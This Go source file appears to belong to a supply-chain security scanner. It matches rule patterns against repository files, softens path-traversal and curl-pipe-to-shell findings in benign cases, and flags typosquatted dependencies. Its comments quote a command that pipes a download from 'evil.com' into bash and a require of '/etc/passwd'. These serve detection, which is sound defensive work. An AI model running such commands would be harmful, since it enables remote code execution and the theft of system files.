package supplychain

import (
	"context"
	"fmt"
	"path"
	"regexp"
	"strings"

	"github.com/famclaw/honeybadger/internal/fetch"
	"github.com/famclaw/honeybadger/internal/scan"
)

// isBinaryContent checks for null bytes in the first 512 bytes.
func isBinaryContent(data []byte) bool {
	limit := 512
	if len(data) < limit {
		limit = len(data)
	}
	for i := 0; i < limit; i++ {
		if data[i] == 0 {
			return true
		}
	}
	return false
}

// compiledPattern holds a compiled regex pattern from a YAML rule.
type compiledPattern struct {
	name        string
	re          *regexp.Regexp
	severity    string
	message     string
	ruleID      string
	moreInfoURL string
	references  []string
}

// dictRule holds a dictionary rule's metadata for typosquat matching.
type dictRule struct {
	Severity    string
	Message     string
	Packages    []string
	RuleID      string
	MoreInfoURL string
	References  []string
}

// Run scans repository files for supply chain risk patterns.
func Run(ctx context.Context, repo *fetch.Repo, opts scan.Options, out chan<- scan.Finding, _ chan<- scan.RuntimeError) {
	// Load patterns and dictionaries from rules (YAML-only, no hardcoded fallbacks).
	var activePatterns []compiledPattern
	var dictRules []dictRule

	if rs := opts.Rules; rs != nil {
		for _, r := range rs.ByScanner("supplychain") {
			switch r.Kind {
			case "pattern":
				for _, cp := range r.CompiledPatterns() {
					activePatterns = append(activePatterns, compiledPattern{
						name:        r.ID,
						re:          cp.Re,
						severity:    r.Severity,
						message:     r.Message,
						ruleID:      r.ID,
						moreInfoURL: r.MoreInfoURL,
						references:  r.References,
					})
				}
			case "dictionary":
				dictRules = append(dictRules, dictRule{
					Severity:    r.Severity,
					Message:     r.Message,
					Packages:    r.Packages,
					RuleID:      r.ID,
					MoreInfoURL: r.MoreInfoURL,
					References:  r.References,
				})
			}
		}
	}

	for filePath, content := range repo.Files {
		select {
		case <-ctx.Done():
			return
		default:
		}

		if isBinaryContent(content) {
			continue
		}

		lines := strings.Split(string(content), "\n")
		for lineNum, line := range lines {
			for _, p := range activePatterns {
				// Skip the committed-binary rule for text files to avoid false positives
				// on source code that mentions bin/ directories (e.g., in comments).
				if p.ruleID == "sc-committed-binary" {
					continue
				}
				if p.re.MatchString(line) {
					sev := p.severity
					// A compile-time module reference (import from, bare
					// import, include_str!/include_bytes!, new URL(…,
					// import.meta.url)) names a relative path at build time —
					// it is not a runtime path traversal. require("../…")
					// resolves at runtime: downgraded only when the resolved
					// path stays inside the package tree. Downgrade to INFO
					// only when EVERY traversal occurrence on the line lies
					// inside one of those; any occurrence outside (e.g.
					// fs.readFileSync on a minified one-liner) keeps the
					// rule's severity.
					if p.ruleID == "sc-path-traversal" && allTraversalMatchesStatic(line, filePath, p.re) {
						sev = scan.SevInfo
					}
					// Piping a download from an official toolchain installer host
					// (rustup, deno, uv, …) is the canonical install command, in
					// notebooks and scripts alike — INFO, never verdict-escalating.
					// Every URL in every match on the line must come from a known
					// installer host; any other host keeps full severity, so a
					// malicious cell that pipes an untrusted URL into a shell —
					// or mentions a known host before the real download target —
					// still escalates.
					if (p.ruleID == "sc-curl-pipe-bash" || p.ruleID == "sc-wget-pipe-bash") &&
						isKnownInstallerPipe(line, p.re) {
						sev = scan.SevInfo
					}
					out <- scan.Finding{
						Type:        "finding",
						Severity:    sev,
						Check:       "supplychain",
						RuleID:      p.ruleID,
						MoreInfoURL: p.moreInfoURL,
						References:  p.references,
						File:        filePath,
						Line:        lineNum + 1,
						Message:     p.message,
						Snippet:     scan.Redact(strings.TrimSpace(line), 120),
					}
				}
			}
		}
	}

	// Typosquat detection using dictionary rules.
	checkTyposquatsWithDictRules(repo, out, dictRules)
}

// staticModuleRefPatterns match compile-time module references that name a
// relative path: ES import/export … from "../…", bare import "../…",
// Rust include_str!/include_bytes!("../…"), and
// new URL("../…", import.meta.url). Each pattern spans the full quoted path
// so traversal matches inside the reference can be tested for containment.
// These are resolved by the language toolchain, not by application code —
// they are not runtime path traversals.
var staticModuleRefPatterns = []*regexp.Regexp{
	regexp.MustCompile(`\b(?:import|export)\b[^\n]*?\bfrom\s*['"]\.\./[^'"]*['"]`),
	regexp.MustCompile(`\bimport\s*['"]\.\./[^'"]*['"]`),
	regexp.MustCompile(`\binclude_(?:str|bytes)!\s*\(\s*['"]\.\./[^'"]*['"]`),
	regexp.MustCompile(`\bnew\s+URL\s*\(\s*['"]\.\./[^'"]*['"]\s*,\s*import\.meta\.url`),
}

// requireRefPattern matches a literal require("../…") call and captures the
// path. require() resolves and reads at runtime, so a traversal inside it is
// a runtime file read: downgraded only when the resolved path stays inside
// the package tree (see requireStaysInTree).
var requireRefPattern = regexp.MustCompile(`\brequire\s*\(\s*['"](\.\./[^'"]*)['"]`)

// allTraversalMatchesStatic inverts the guard deliberately: instead of
// enumerating runtime calls (a denylist that is always incomplete —
// writeFileSync, appendFile, fs.promises.*, …), it downgrades only when every
// occurrence of the rule's traversal pattern on the line lies inside a
// compile-time module reference span, or inside a require("../…") whose
// resolved path stays inside the package tree. Any occurrence outside those
// — including runtime reads by unlisted APIs — keeps the rule's severity.
func allTraversalMatchesStatic(line, filePath string, traversalRE *regexp.Regexp) bool {
	matches := traversalRE.FindAllStringIndex(line, -1)
	if len(matches) == 0 {
		return false
	}
	var spans [][]int
	for _, re := range staticModuleRefPatterns {
		spans = append(spans, re.FindAllStringIndex(line, -1)...)
	}
	for _, m := range matches {
		if spanContains(spans, m) || requireStaysInTree(line, filePath, m) {
			continue
		}
		return false
	}
	return true
}

func spanContains(spans [][]int, m []int) bool {
	for _, s := range spans {
		if m[0] >= s[0] && m[1] <= s[1] {
			return true
		}
	}
	return false
}

// requireStaysInTree reports whether the traversal match m lies inside a
// literal require("../…") call whose resolved path stays inside the package
// tree — i.e. does not climb above the repository root. A require that
// resolves outside the tree (e.g. require("../../../etc/passwd")) is a
// runtime read of a foreign file and keeps the rule's severity.
func requireStaysInTree(line, filePath string, m []int) bool {
	for _, sm := range requireRefPattern.FindAllStringSubmatchIndex(line, -1) {
		if m[0] < sm[0] || m[1] > sm[1] {
			continue
		}
		resolved := path.Join(path.Dir(filePath), line[sm[2]:sm[3]])
		if !strings.HasPrefix(resolved, "../") {
			return true
		}
	}
	return false
}

// knownInstallerHosts are official toolchain installer domains whose
// curl|sh / wget|sh one-liners are the canonical install command. Piping
// these is expected usage, not a threat — downgraded to INFO. Any other host
// keeps full severity, including inside notebooks.
var knownInstallerHosts = map[string]bool{
	"sh.rustup.rs":   true,
	"rustup.rs":      true,
	"deno.land":      true,
	"astral.sh":      true,
	"bun.sh":         true,
	"get.ollama.com": true,
	"ollama.com":     true,
	"get.pnpm.io":    true,
}

// installerURLPattern matches an http(s) URL and captures its host.
var installerURLPattern = regexp.MustCompile(`https?://([^/'"\s|]+)`)

// isKnownInstallerPipe reports whether every URL in every rule match on the
// line pipes from a known toolchain installer host. All matches and all URLs
// within each matched segment are inspected — not just the first — so a
// command that mentions a known installer host before the actual download
// target (e.g. curl -e https://sh.rustup.rs https://evil.com/x | bash) is
// never downgraded. A line with no URL at all keeps the rule's severity.
func isKnownInstallerPipe(line string, ruleRE *regexp.Regexp) bool {
	matches := ruleRE.FindAllString(line, -1)
	if len(matches) == 0 {
		return false
	}
	found := false
	for _, seg := range matches {
		for _, m := range installerURLPattern.FindAllStringSubmatch(seg, -1) {
			found = true
			if !knownInstallerHosts[strings.ToLower(m[1])] {
				return false
			}
		}
	}
	return found
}

// checkTyposquatsWithDictRules parses dependency names from package.json and requirements.txt
// and compares them against dictionary rule packages using edit distance.
// Each finding carries the rule's severity and message.
func checkTyposquatsWithDictRules(repo *fetch.Repo, out chan<- scan.Finding, dicts []dictRule) {
	depNames := extractDependencyNames(repo)
	for _, dep := range depNames {
		for _, dr := range dicts {
			for _, pkg := range dr.Packages {
				if dep == pkg {
					continue
				}
				dist := scan.EditDistance(dep, pkg)
				// Flag if edit distance is 1 or 2 (close but not identical)
				if dist > 0 && dist <= 2 {
					out <- scan.Finding{
						Type:        "finding",
						Severity:    dr.Severity,
						Check:       "supplychain",
						RuleID:      dr.RuleID,
						MoreInfoURL: dr.MoreInfoURL,
						References:  dr.References,
						Message:     fmt.Sprintf("%s: %q resembles %q (edit distance %d)", dr.Message, dep, pkg, dist),
						Package:     dep,
					}
				}
			}
		}
	}
}

// extractDependencyNames reads package.json and requirements.txt for dependency names.
func extractDependencyNames(repo *fetch.Repo) []string {
	var names []string

	// Parse package.json dependencies
	if content, ok := repo.Files["package.json"]; ok {
		names = append(names, parsePackageJSONDepNames(string(content))...)
	}

	// Parse requirements.txt
	if content, ok := repo.Files["requirements.txt"]; ok {
		for _, line := range strings.Split(string(content), "\n") {
			line = strings.TrimSpace(line)
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			// Split on ==, >=, <=, ~=, != etc
			for _, sep := range []string{"==", ">=", "<=", "~=", "!=", ">"} {
				if idx := strings.Index(line, sep); idx > 0 {
					line = line[:idx]
					break
				}
			}
			names = append(names, strings.TrimSpace(line))
		}
	}

	return names
}

// parsePackageJSONDepNames extracts dependency names from package.json content.
// Uses simple string parsing to avoid importing encoding/json here.
func parsePackageJSONDepNames(content string) []string {
	var names []string
	inDeps := false
	braceDepth := 0

	for _, line := range strings.Split(content, "\n") {
		trimmed := strings.TrimSpace(line)

		// Check if we're entering a dependencies section
		if strings.Contains(trimmed, `"dependencies"`) ||
			strings.Contains(trimmed, `"devDependencies"`) ||
			strings.Contains(trimmed, `"peerDependencies"`) ||
			strings.Contains(trimmed, `"optionalDependencies"`) {
			inDeps = true
			braceDepth = 0
			if strings.Contains(trimmed, "{") {
				braceDepth++
			}
			continue
		}

		if inDeps {
			if strings.Contains(trimmed, "{") {
				braceDepth++
			}
			if strings.Contains(trimmed, "}") {
				braceDepth--
				if braceDepth <= 0 {
					inDeps = false
					continue
				}
			}

			// Extract package name: "name": "version"
			if idx := strings.Index(trimmed, `"`); idx >= 0 {
				rest := trimmed[idx+1:]
				if end := strings.Index(rest, `"`); end > 0 {
					name := rest[:end]
					if name != "" && !strings.Contains(name, ":") {
						names = append(names, name)
					}
				}
			}
		}
	}

	return names
}
